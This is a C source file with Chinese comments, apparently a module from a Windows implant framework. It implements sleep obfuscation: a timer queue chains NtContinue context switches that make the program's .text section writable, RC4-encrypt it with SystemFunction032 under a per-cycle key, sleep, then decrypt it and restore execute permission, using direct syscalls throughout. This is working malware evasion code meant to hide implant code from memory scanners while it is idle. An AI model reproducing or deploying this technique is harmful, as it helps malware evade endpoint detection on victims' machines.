#include "SleepObf.h"
#include "Globals.h"
#include "Memory.h"
#include "Syscalls.h"

/** @brief 生成每次休眠周期独立的 16 字节动态密钥（基于 TSC 与栈地址熵混合） */
static VOID GenerateEphemeralKey(BYTE keyBuf[16]) {
    DWORD64 state = __rdtsc() ^ (DWORD64)(ULONG_PTR)keyBuf ^ 0x9E3779B97F4A7C15ULL;
    for (DWORD i = 0; i < 2; i++) {
        state ^= state >> 12;
        state ^= state << 25;
        state ^= state >> 27;
        DWORD64 val = state * 0x2545F4914F6CDD1DULL;
        for (DWORD b = 0; b < 8; b++) {
            keyBuf[i * 8 + b] = (BYTE)((val >> (b * 8)) & 0xFF);
        }
    }
}

/** @brief 使用 volatile 擦除栈上的临时密钥缓冲 */
static VOID WipeKeyBuffer(volatile BYTE* buf, SIZE_T len) {
    for (SIZE_T i = 0; i < len; i++) {
        buf[i] = 0;
    }
}

/** @brief Timer 回调函数：触发指定内核事件以同步上下文捕获或唤醒主线程 */
static VOID NTAPI EventSet(PVOID Parameter, BOOLEAN TimerOrWaitFired) {
    (VOID)TimerOrWaitFired;
    CHARON_NT(NtSetEvent)(Parameter, NULL);
}

/**
 * @brief 通过计时器队列与 NtContinue 执行 .text 节加密休眠
 *
 * @details 先将 .text 节改为可读写并使用 SystemFunction032（RC4）加密，
 *          休眠指定毫秒后解密并恢复可执行权限，最后触发唤醒事件。
 *
 * @param[in]  time  休眠时长（毫秒，小于 100 时直接返回）
 */
VOID SleepObf(DWORD time) {
    if (time < 100) {
        return;
    }

    CONTEXT OriginCtx = { 0 };
    CONTEXT ProtRW    = { 0 };
    CONTEXT Encode    = { 0 };
    CONTEXT ToSleep   = { 0 };
    CONTEXT Decode    = { 0 };
    CONTEXT ProtRX    = { 0 };
    CONTEXT Awaking   = { 0 };

    /* 创建 Timer 队列与同步事件 */
    HANDLE hTimerQueue = NULL;
    HANDLE EvtWait     = NULL;
    HANDLE EvtAwake    = NULL;

    if (NT_SUCCESS(API.RtlCreateTimerQueue(&hTimerQueue))) {
        if (NT_SUCCESS(CHARON_NT(NtCreateEvent)(&EvtWait, 0x1F0003, NULL, NotificationEvent, FALSE)) &&
            NT_SUCCESS(CHARON_NT(NtCreateEvent)(&EvtAwake, 0x1F0003, NULL, NotificationEvent, FALSE))) {
            HANDLE hTimer[8] = { 0 };
            if (NT_SUCCESS(API.RtlCreateTimer(hTimerQueue, &hTimer[0], (WAITORTIMERCALLBACK)(PVOID)API.RtlCaptureContext, &OriginCtx, 0, 0, 0x00000020))) {
                API.RtlCreateTimer(hTimerQueue, &hTimer[1], EventSet, EvtWait, 50, 0, 0x0000000C);

                API.WaitForSingleObjectEx(EvtWait, 0xFFFFFFFF, FALSE);

                /* 预留 x64 函数调用返回地址槽位，使 NtContinue 恢复后栈帧对齐 */
                OriginCtx.Rsp -= 8;

                /* 复制基准上下文并编排 6 阶段回调链 */
                MemCopy(&ProtRW, &OriginCtx, sizeof(CONTEXT));
                MemCopy(&Encode, &OriginCtx, sizeof(CONTEXT));
                MemCopy(&ToSleep, &OriginCtx, sizeof(CONTEXT));
                MemCopy(&Decode, &OriginCtx, sizeof(CONTEXT));
                MemCopy(&ProtRX, &OriginCtx, sizeof(CONTEXT));
                MemCopy(&Awaking, &OriginCtx, sizeof(CONTEXT));

                DWORD ProtVal = 0;
                ProtRW.Rip = (DWORD64)API.VirtualProtect;
                ProtRW.Rcx = (DWORD64)Text.addr;
                ProtRW.Rdx = Text.size;
                ProtRW.R8  = PAGE_READWRITE;
                ProtRW.R9  = (DWORD64)&ProtVal;

                BYTE    keyBytes[16] = { 0 };
                GenerateEphemeralKey(keyBytes);
                USTRING key = { 16, 16, keyBytes };
                USTRING t   = { Text.size, Text.size, Text.addr };

                Encode.Rip = (DWORD64)API.SystemFunction032;
                Encode.Rcx = (DWORD64)&t;
                Encode.Rdx = (DWORD64)&key;

                ToSleep.Rip = (DWORD64)API.WaitForSingleObjectEx;
                ToSleep.Rcx = (DWORD64)(LONG_PTR)-1;
                ToSleep.Rdx = time;
                ToSleep.R8  = FALSE;

                Decode.Rip = (DWORD64)API.SystemFunction032;
                Decode.Rcx = (DWORD64)&t;
                Decode.Rdx = (DWORD64)&key;

                ProtRX.Rip = (DWORD64)API.VirtualProtect;
                ProtRX.Rcx = (DWORD64)Text.addr;
                ProtRX.Rdx = Text.size;
                ProtRX.R8  = PAGE_EXECUTE_READ;
                ProtRX.R9  = (DWORD64)&ProtVal;

                Awaking.Rip = (DWORD64)CHARON_NT(NtSetEvent);
                Awaking.Rcx = (DWORD64)EvtAwake;
                Awaking.Rdx = 0;

                /* 通过 NtContinue 依次切换上下文完成加密、休眠、解密与唤醒 */
                API.RtlCreateTimer(hTimerQueue, &hTimer[2], (WAITORTIMERCALLBACK)(PVOID)API.NtContinue, &ProtRW,  100, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[3], (WAITORTIMERCALLBACK)(PVOID)API.NtContinue, &Encode,  200, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[4], (WAITORTIMERCALLBACK)(PVOID)API.NtContinue, &ToSleep, 300, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[5], (WAITORTIMERCALLBACK)(PVOID)API.NtContinue, &Decode,  400, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[6], (WAITORTIMERCALLBACK)(PVOID)API.NtContinue, &ProtRX,  500, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[7], (WAITORTIMERCALLBACK)(PVOID)API.NtContinue, &Awaking, 600, 0, 0x00000020);

                API.WaitForSingleObjectEx(EvtAwake, 0xFFFFFFFF, FALSE);
                WipeKeyBuffer(keyBytes, sizeof(keyBytes));
            }

            if (EvtWait) {
                CHARON_NT(NtClose)(EvtWait);
                EvtWait = NULL;
            }
            if (EvtAwake) {
                CHARON_NT(NtClose)(EvtAwake);
                EvtAwake = NULL;
            }
        }

        if (hTimerQueue) {
            API.RtlDeleteTimerQueueEx(hTimerQueue, (HANDLE)(LONG_PTR)-1);
            hTimerQueue = NULL;
        }
    }
}
